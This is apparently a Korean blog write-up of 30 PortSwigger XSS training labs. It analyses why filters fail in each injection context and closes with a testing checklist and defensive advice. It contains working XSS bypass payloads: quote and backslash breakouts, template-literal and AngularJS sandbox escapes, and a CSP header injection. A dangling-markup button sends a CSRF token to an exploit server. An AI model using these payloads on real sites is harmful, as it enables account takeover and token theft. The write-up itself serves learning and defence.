+++
date = '2026-06-10T14:00:00+09:00'
draft = false
title = '[Lab] PortSwigger XSS - 입력 위치에 따른 실행 조건 분석'
summary = "PortSwigger XSS 30문제에서 서버가 막은 문자와 실제로 실행된 입력을 비교하고, 입력이 나온 위치마다 무엇을 확인해야 하는지 정리"
toc = true
tags = ["XSS", "PortSwigger", "CSP"]
aliases = ['/note/note-portswigger---cross-site-scriptingxss-토픽-정리/']
+++

---

## 들어가며

XSS를 진단할 때 나는 입력한 값이 화면에 나오는 곳을 찾으면 항상 `'"<>` 같은 문자를 먼저 넣어 본다.  
이때 응답에서 `<`와 `>`가 `&lt;`와 `&gt;`로 바뀌어 있으면, 태그를 넣을 수 없으니 막힌 곳처럼 보인다.

그런데 PortSwigger의 [XSS 문제 30개](/write-up/portswigger/xss/)를 풀다 보면 서버가 꺾쇠를 막아 둔 문제가 일곱 개 나오고, 일곱 문제 모두 `alert()`가 실행된다.

> 분명히 문자를 막았는데 왜 실행됐을까?

---

## 꺾쇠를 막은 일곱 문제

각 문제에서 입력이 들어간 곳과 서버가 막은 문자, 실제로 실행된 입력을 나란히 놓으면 다음과 같다.

| 입력이 들어간 곳 | 막은 문자 | 실행된 입력 |
| --- | --- | --- |
| [`<input>`의 `value` 속성](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-into-attribute-with-angle-brackets-html-encoded/) | `<>` | `x" autofocus onfocus="alert(1)` |
| [`<link>`의 `href` 속성](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-in-canonical-link-tag/) | `<>` | `'accesskey='x'onclick='alert(1)` |
| [JavaScript 문자열](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-into-a-javascript-string-with-angle-brackets-html-encoded/) | `<>` | `';alert(1);var foo='` |
| [JavaScript 문자열](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-into-a-javascript-string-with-angle-brackets-and-double-quotes-html-encoded-and-single-quotes-escaped/) | `<>"'` | `\';alert(1);//` |
| [`onclick` 안의 JavaScript 문자열](/write-up/portswigger/xss/write-up-portswigger---stored-xss-into-onclick-event-with-angle-brackets-and-double-quotes-html-encoded-and-single-quotes-and-backslash-escaped/) | `<>"'\` | `http:&#39;);alert(&#39;1` |
| [템플릿 리터럴](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-into-a-template-literal-with-angle-brackets-single-double-quotes-backslash-and-backticks-unicode-escaped/) | `` <>"'\` `` | `${alert(1)}` |
| [AngularJS가 처리하는 본문](/write-up/portswigger/xss/write-up-portswigger---dom-xss-in-angularjs-expression-with-angle-brackets-and-double-quotes-html-encoded/) | `<>"` | `{{$on.constructor('alert(1)')()}}` |

실행된 입력 일곱 개에는 꺾쇠가 하나도 없다.

꺾쇠는 태그를 새로 만들 때 필요한 문자다. 아무것도 막지 않은 [검색](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-into-html-context-with-nothing-encoded/)과 [댓글](/write-up/portswigger/xss/write-up-portswigger---stored-xss-into-html-context-with-nothing-encoded/) 문제에서는 입력이 `<h1>`이나 `<p>` 태그 사이에 들어가서, 코드를 실행하려면 `<script>` 태그를 새로 만들어야 했다.  
하지만 표의 위쪽 세 문제에서는 입력이 이미 태그의 속성이나 스크립트 안에 들어가 있다. 여기서는 값을 감싼 따옴표만 닫으면 그 뒤에 쓴 내용이 속성이나 코드가 된다.

```html
<input type="text" name="search" value="x" autofocus onfocus="alert(1)">
```

```javascript
var searchTerms = '';alert(1);var foo='';
```

즉, 이 세 곳에서 필요한 문자는 따옴표였고 따옴표는 막혀 있지 않았다.  
그렇다면 따옴표까지 막으면 되지 않을까?

---

## 따옴표 앞에 역슬래시 붙이기

JavaScript 문자열 안에서 따옴표를 막을 때는 보통 앞에 역슬래시를 붙인다. `\'`는 문자열을 끝내지 않고 따옴표 글자 하나로 처리되기 때문이다.  
표의 [네 번째 문제](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-into-a-javascript-string-with-angle-brackets-and-double-quotes-html-encoded-and-single-quotes-escaped/)도 이 방식으로 `'`를 `\'`로 바꾼다. 그런데 역슬래시를 직접 입력하면 그대로 남는다.

```text
입력한 값
\';alert(1);//

서버를 거친 값
\\';alert(1);//
```

서버가 붙인 역슬래시와 입력한 역슬래시가 만나 `\\`가 되었다. JavaScript는 이를 역슬래시 글자 하나로 읽고, 바로 뒤의 `'`에서 문자열을 끝낸다.

[검색 결과를 JSON으로 받는 문제](/write-up/portswigger/xss/write-up-portswigger---reflected-dom-xss/)도 같은 방법으로 풀린다. 서버는 `"`를 `\"`로 바꾸지만 역슬래시는 그대로 두고, 페이지의 스크립트는 이 JSON을 `eval()`로 실행한다. 여기서는 `\"-alert(1)}//`를 넣어 문자열을 닫는다.

그러면 역슬래시까지 처리하면 어떻게 될까? [따옴표와 역슬래시를 모두 이스케이프하는 문제](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-into-a-javascript-string-with-single-quote-and-backslash-escaped/)에서는 문자열을 닫을 수 없다. 대신 이 문제는 꺾쇠를 막지 않아서, 다음 입력이 실행된다.

```html
<script>
    var searchTerms = '</script><script>alert(1)</script><script>';
</script>
```

JavaScript로만 보면 `</script>`는 따옴표로 감싼 글자일 뿐이다.  
하지만 브라우저는 JavaScript를 실행하기 전에 HTML부터 파싱해 `<script>`가 어디서 끝나는지 정한다. [HTML Standard - Script data state](https://html.spec.whatwg.org/multipage/parsing.html#script-data-state) 규칙에는 따옴표를 확인하는 단계가 없으므로, 문자열 안에 있는 `</script>`에서도 스크립트가 끝난다. 그 뒤의 `<script>alert(1)</script>`는 새로운 스크립트로 실행된다.

앞의 두 문제는 역슬래시를 빠뜨렸고, 이 문제는 꺾쇠를 빠뜨렸다. 그렇다면 따옴표와 역슬래시, 꺾쇠를 하나도 빠뜨리지 않고 막으면 안전할까?

---

## 같은 필터, 다른 위치

PortSwigger의 문제는 막는 문자와 입력 위치가 함께 바뀐다. 무엇이 결과를 가르는지 보기 위해 필터는 하나로 고정하고 위치만 바꾸었다.

```javascript
const filter = s => s
  .replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;')
  .replace(/\\/g, '\\\\').replace(/'/g, "\\'").replace(/`/g, '\\`');
```

지금까지 나온 문자를 모두 처리하는 필터다. 이 필터를 거친 값을 `<script>` 안의 문자열, `onclick` 안의 문자열, `<script>` 안의 템플릿 리터럴에 각각 넣은 결과는 다음과 같다.

| 넣은 값 | `var q = '…';` | `onclick="track('…')"` | ``var q = `…`;`` |
| --- | --- | --- | --- |
| `'-alert(1)-'` | 막힘 | 막힘 | 막힘 |
| `\'-alert(1)//` | 막힘 | 막힘 | 막힘 |
| `</script><script>alert(1)</script>` | 막힘 | 막힘 | 막힘 |
| `&#39;-alert(1)-&#39;` | 막힘 | **실행** | 막힘 |
| `${alert(1)}` | 막힘 | 막힘 | **실행** |

*같은 필터를 거친 값을 Chrome 156에서 실행한 결과 (`onclick`은 링크를 누른 결과)*

첫 번째 위치에서는 다섯 개가 모두 막혔다. 그런데 나머지 두 위치에서는 서로 다른 값이 하나씩 실행된다.

`onclick`의 코드는 JavaScript이면서 HTML 속성 값이다. 서버가 검사할 때 `&#39;`에는 따옴표가 없지만, 브라우저는 속성 값을 읽으면서 `&#39;`를 `'`로 바꾼 다음 JavaScript로 실행한다. `<script>` 안에서는 [엔티티를 해석하지 않으므로](/analysis/analysis-브라우저의-인코딩-해석-규칙-분석/) 같은 값이 실행되지 않는다.  
필터에서 `&`까지 `&amp;`로 바꾸면 이 값은 막힌다. 하지만 템플릿 리터럴의 `${alert(1)}`은 그 뒤에도 그대로 실행된다.

템플릿 리터럴은 `${}` 안을 식으로 계산해서 결과를 문자열에 넣는다. 문자열을 닫지 않아도 코드가 실행되므로, 문자열을 닫는 문자를 아무리 막아도 영향이 없다.

링크 주소에서도 비슷한 일이 생긴다. [작성자 링크의 `href`](/write-up/portswigger/xss/write-up-portswigger---stored-xss-into-anchor-href-attribute-with-double-quotes-html-encoded/)나 [Back 링크의 `href`](/write-up/portswigger/xss/write-up-portswigger---dom-xss-in-jquery-anchor-href-attribute-sink-using-location.search-source/)처럼 주소 전체를 입력할 수 있으면 `javascript:alert(1)`을 넣는 것으로 충분하다.  
[`javascript:` 주소 안의 문자열에 입력이 들어가는 문제](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-in-a-javascript-url-with-some-characters-blocked/)에서는 `%27`이 `&#39;`와 같은 역할을 한다. 응답에는 `%27`로 남아 있지만 링크를 누르면 `'`로 디코딩된 뒤 실행된다. 이 문제는 소괄호와 공백까지 막지만, `onerror`에 `alert`를 넣고 `throw`로 오류를 일으키면 괄호 없이도 `alert`가 호출된다.

결국 서버가 같은 문자를 막아도, 브라우저가 그 위치의 값을 어떤 규칙으로 읽는지에 따라 결과가 달라진다.

---

## `{{1+1}}`을 검색하면 2가 나온다

그런데 처음 표의 마지막 문제는 브라우저의 규칙만으로 설명되지 않는다.  
이 문제에서 `{{1+1}}`을 검색하면 검색어 자리에 `2`가 나온다.

![{{1+1}}을 검색하자 검색 결과에 2가 표시된 화면](images/angularjs-2.png)

*그림 1. [AngularJS 문제](/write-up/portswigger/xss/write-up-portswigger---dom-xss-in-angularjs-expression-with-angle-brackets-and-double-quotes-html-encoded/)에서 `{{1+1}}`을 검색한 결과*

`{{ }}`는 HTML 문법도 JavaScript 문법도 아니다. 이 페이지는 AngularJS를 불러오고, AngularJS는 `ng-app`이 붙은 요소 안에서 `{{ }}`를 찾아 그 안의 식을 계산한다. 브라우저가 해석을 마친 화면을 라이브러리가 한 번 더 해석하는 것이다.

이 식은 [`window`가 아닌 scope 객체를 기준으로 계산](https://docs.angularjs.org/guide/expression)되므로 `{{alert(1)}}`은 바로 실행되지 않는다. 그래서 scope에 있는 함수 `$on`의 `constructor`, 즉 문자열을 함수로 만드는 `Function`을 꺼내 쓴다.

```javascript
{{$on.constructor('alert(1)')()}}
```

나는 30문제 중 AngularJS를 이용하는 expert 문제에서 막혔다. 앞의 문제들은 브라우저가 입력을 어떻게 처리하는지 알면 풀 수 있었지만, 여기서는 그 위에서 동작하는 프레임워크를 새로 배워야 했다.  
AngularJS 1.6 이전 버전에는 식이 `Function` 같은 위험한 객체에 접근하지 못하게 검사하는 샌드박스가 있다. [따옴표까지 쓸 수 없는 문제](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-with-angularjs-sandbox-escape-without-strings/)에서 사용한 입력은 다음과 같다.

```javascript
toString().constructor.prototype.charAt=[].join;
[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

첫 줄은 샌드박스가 검사할 때 사용하는 문자열 함수 `charAt`을 다른 함수로 바꿔 검사가 제대로 되지 않게 한다. 둘째 줄은 따옴표 없이 문자 코드로 `x=alert(1)`을 만들고, 이를 식으로 계산하는 `orderBy`에 넘긴다.

AngularJS는 1.6에서 샌드박스를 없앴다. [AngularJS 보안 가이드](https://docs.angularjs.org/guide/security)는 식을 제어할 수 있으면 샌드박스가 있어도 항상 JavaScript 실행까지 이를 수 있었다고 설명하고, 사용자가 템플릿을 바꿀 수 없게 만들라고 한다. 여기서도 막아야 했던 것은 입력이 `ng-app` 안에 들어가는 일이었다.

---

## 태그는 들어갔는데 실행되지 않을 때

지금까지는 입력이 코드로 해석되면 대부분 바로 실행됐다. 그런데 [검색어를 `innerHTML`로 넣는 문제](/write-up/portswigger/xss/write-up-portswigger---dom-xss-in-innerhtml-sink-using-source-location.search/)에서는 `<script>alert(1)</script>`가 태그로 들어가도 아무 일이 일어나지 않는다. `innerHTML`로 넣은 `<script>`는 실행되지 않기 때문이다([InnerHTML과 Script 태그 분석](/analysis/analysis-innerhtml과-script-태그-분석/)).  
이때는 `<img src=x onerror="alert(1)">`처럼 스스로 이벤트를 일으키는 태그를 넣는다. 이미지를 불러오지 못하면 `onerror`가 실행된다.

[댓글을 `innerHTML`로 넣는 문제](/write-up/portswigger/xss/write-up-portswigger---stored-dom-xss/)도 마지막에는 같은 태그를 쓴다. 이 문제는 `replace('<', '&lt;')`로 꺾쇠를 막지만, 문자열을 넘긴 `replace()`는 처음 나온 하나만 바꾼다. 그래서 `<<img onerror=alert(1) src='>'>`처럼 앞에 꺾쇠를 하나 더 붙이면 뒤의 태그가 남는다.

[태그와 이벤트 이름을 막는 문제](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-into-html-context-with-most-tags-and-attributes-blocked/)에서는 이벤트가 일어날 상황까지 만들어야 했다. Burp Intruder로 이름을 하나씩 넣어 보면 `<body>` 태그와 `onresize` 이벤트가 통과하지만, `<body onresize=print()>`는 창 크기가 바뀌어야 실행된다. 그래서 이 페이지를 iframe으로 열고, 로드가 끝나면 iframe의 너비를 바꾼다.

```html
<iframe
  src="https://<lab-id>.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E"
  onload="this.style.width='100px'">
</iframe>
```

다른 문제에서도 필터를 통과한 입력마다 실행되는 시점이 다르다.

| 통과한 입력 | 코드가 실행되는 시점 |
| --- | --- |
| [`<xss id=x onfocus=… tabindex=1>`](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-into-html-context-with-all-tags-blocked-except-custom-ones/) | 주소 끝의 `#x`로 요소에 포커스가 갈 때 |
| [`<svg><animateTransform onbegin=…>`](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-with-some-svg-markup-allowed/) | 페이지가 열리고 애니메이션이 시작될 때 |
| [`#<img src=x onerror=print()>`](/write-up/portswigger/xss/write-up-portswigger---dom-xss-in-jquery-selector-sink-using-a-hashchange-event/) | iframe으로 연 뒤 `#` 뒤쪽을 바꿔 `hashchange`가 일어날 때 |
| [`<link … accesskey='x' onclick=…>`](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-in-canonical-link-tag/) | 사용자가 단축키를 누를 때 |
| [`<a><animate attributeName="href" values="javascript:…">`](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-with-event-handlers-and-href-attributes-blocked/) | 사용자가 링크를 누를 때 |

마지막 문제는 모든 이벤트 핸들러와 `href` 속성을 막는다. 하지만 `<animate>`는 `attributeName`에 적은 속성을 나중에 바꾸는 태그라서, `href`가 속성 이름 대신 값으로 들어가 필터를 지나간다.

아래쪽 두 문제는 피해자가 직접 눌러야 실행되고, 나머지는 페이지를 여는 것만으로 실행된다. 같은 XSS라도 실제 위험도를 정할 때 차이가 나는 부분이다.

---

## CSP가 실행을 막고 있다면

필터를 지나고 이벤트까지 일으켜도 CSP가 실행을 막을 수 있다. [CSP가 적용된 검색 문제](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-protected-by-csp-with-csp-bypass/)에서 `<script>alert(1)</script>`는 응답에 그대로 들어가지만, `script-src 'self'` 때문에 실행되지 않는다.

이 문제의 응답 헤더에는 입력이 들어가는 곳이 하나 더 있다. `token` 파라미터의 값이 `report-uri` 뒤에 붙는다.

```http
Content-Security-Policy: default-src 'self'; object-src 'none'; script-src 'self'; style-src 'self'; report-uri /csp-report?token=xss
```

CSP는 세미콜론으로 지시어를 나눈다. 따라서 `token`에 `;script-src-elem 'unsafe-inline'`을 넣으면 정책에 새로운 지시어가 생기고, `<script>` 태그에는 `script-src`보다 [`script-src-elem`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/script-src-elem)이 먼저 적용되어 막혔던 스크립트가 실행된다. 속성에서 따옴표로 값을 닫던 것과 같은 일을 헤더에서는 세미콜론이 한다.

정책을 바꿀 수 없을 때도 이미 허용된 코드가 입력을 읽는다면 실행될 수 있다. [AngularJS와 CSP가 함께 있는 문제](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-with-angularjs-sandbox-escape-and-csp/)의 `ng-focus`는 브라우저의 이벤트 속성이 아니라 AngularJS가 읽는 속성이다. 허용된 파일인 AngularJS가 식을 대신 계산하므로 CSP의 인라인 스크립트 제한에 걸리지 않는다.

그렇다면 스크립트를 전혀 실행할 수 없는 곳은 안전할까?  
지금까지는 `alert()`나 `print()`가 실행되면 풀리는 문제였지만, 실제 공격에서는 실행된 스크립트로 [세션 쿠키](/write-up/portswigger/xss/write-up-portswigger---exploiting-cross-site-scripting-to-steal-cookies/)나 [자동 완성된 비밀번호](/write-up/portswigger/xss/write-up-portswigger---exploiting-cross-site-scripting-to-capture-passwords/)를 읽고, [CSRF 토큰](/write-up/portswigger/xss/write-up-portswigger---exploiting-xss-to-bypass-csrf-defenses/)을 읽어 피해자의 이메일을 바꿀 수도 있다. 그런데 [CSP가 더 엄격한 문제](/write-up/portswigger/xss/write-up-portswigger---reflected-xss-protected-by-very-strict-csp-with-dangling-markup-attack/)에서는 이 CSRF 토큰을 스크립트 없이 얻는다.

```html
hacker@evil-user.net"><button
  formaction="https://<exploit-id>.exploit-server.net/exploit"
  formmethod="get">Click</button>
```

CSRF 토큰이 든 폼 안에 버튼을 하나 넣으면, 사용자가 버튼을 누를 때 토큰이 함께 공격자의 서버로 전송된다. 폼을 보낼 주소는 `form-action` 지시어가 제한하는데 이 정책에는 빠져 있고, [`default-src`를 적어도 `form-action`에는 적용되지 않는다](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/form-action).

---

## 진단할 때 무엇부터 넣어 볼까

처음에 말한 `'"<>`으로 돌아가 보자. 이 네 문자만 넣고 응답을 보면 앞의 문제 중 여럿을 놓친다.

- `\`를 처리하는지 알 수 없다. 따옴표가 `\'`로 바뀐 것만 보고 지나가게 된다.
- `${}`, `{{}}`, `&#39;`, `javascript:`은 네 문자가 모두 막힌 위치에서도 실행될 수 있다.
- `document.write()`를 쓰는 [추적 이미지](/write-up/portswigger/xss/write-up-portswigger---dom-xss-in-document.write-sink-using-source-location.search/)와 [재고 확인](/write-up/portswigger/xss/write-up-portswigger---dom-xss-in-document.write-sink-using-source-location.search-inside-a-select-element/) 문제처럼 브라우저의 스크립트가 주소에서 값을 읽어 넣으면, 태그는 응답 원문이 아니라 개발자 도구의 Elements에서 확인된다. 주소의 `#` 뒤에 넣은 값은 서버로 전송되지도 않는다.

그렇다고 문자를 한꺼번에 많이 넣으면, 필터에 걸렸을 때 어느 문자 때문인지 알기 어렵다.  
그래서 먼저 `k7xq2m9a`처럼 특수문자가 없는 짧은 문자열을 넣어 값이 나오는 위치부터 모두 찾는 편이 낫다. [PortSwigger의 진단 절차](https://portswigger.net/web-security/cross-site-scripting/reflected)도 8자 정도의 영문자와 숫자로 위치를 먼저 확인한다. 같은 값이 여러 위치에 나오기도 하는데, 앞의 [`onclick` 문제](/write-up/portswigger/xss/write-up-portswigger---stored-xss-into-onclick-event-with-angle-brackets-and-double-quotes-html-encoded-and-single-quotes-and-backslash-escaped/)에서는 Website에 입력한 값이 `href`와 `onclick` 두 곳에 들어간다.

위치를 찾았으면 그 위치에서 의미가 있는 값만 넣어 본다.

| 값이 나온 위치 | 넣어 볼 값 | 이렇게 되면 더 확인한다 |
| --- | --- | --- |
| HTML 본문 | `<b>`, `{{7*7}}` | 태그로 들어가거나 `49`로 바뀐다 |
| 태그의 속성 값 | 값을 감싼 따옴표 | 속성 값이 닫힌다 |
| 링크 주소 | `javascript:` | 주소 맨 앞에 그대로 남는다 |
| 이벤트 속성 | `&#39;` | `&`가 `&amp;`로 바뀌지 않는다 |
| `<script>` 안의 문자열 | 값을 감싼 따옴표, `\`, `</script>` | 하나라도 그대로 남는다 |
| 템플릿 리터럴 | `${7*7}` | `49`로 바뀐다 |
| CSP 헤더 | `;` | 그대로 남는다 |
| 응답에는 없고 Elements에만 있음 | 값을 넣는 스크립트를 찾는다 | `innerHTML`, `document.write()`, `eval()`, `$()`로 전달된다 |

---

## 마치며

꺾쇠를 막았는데도 실행된 것은, 입력이 들어간 위치에서 코드를 실행하는 데 꺾쇠가 필요하지 않았기 때문이다.  
속성과 JavaScript 문자열에서는 따옴표가, CSP 헤더에서는 세미콜론이 필요한 문자였고, 템플릿 리터럴과 AngularJS에서는 값을 닫을 필요도 없었다.

그래서 응답에서 `&lt;`를 보았을 때는, 그 문자가 이 위치에서 정말 필요한 문자였는지까지 확인해 볼 필요가 있다고 생각한다.  
막는 쪽에서도 마찬가지다. 같은 필터를 거친 값이 `<script>` 안에서는 막히고 `onclick`에서는 실행된 것처럼, 문자를 처리하는 방법은 값을 출력할 위치에 맞춰 정해야 한다.

30문제를 풀고 나서는 XSS가 발생할 수 있는 지점을 보는 시야가 넓어졌다. 평소라면 그냥 지나갔을 부분도 이제는 XSS가 될 수 있는 곳으로 보인다.

---

> 참고자료  
> https://portswigger.net/web-security/cross-site-scripting  
> https://portswigger.net/web-security/cross-site-scripting/contexts  
> https://portswigger.net/web-security/cross-site-scripting/reflected  
> https://html.spec.whatwg.org/multipage/parsing.html#script-data-state  
> https://docs.angularjs.org/guide/security  
> https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy  
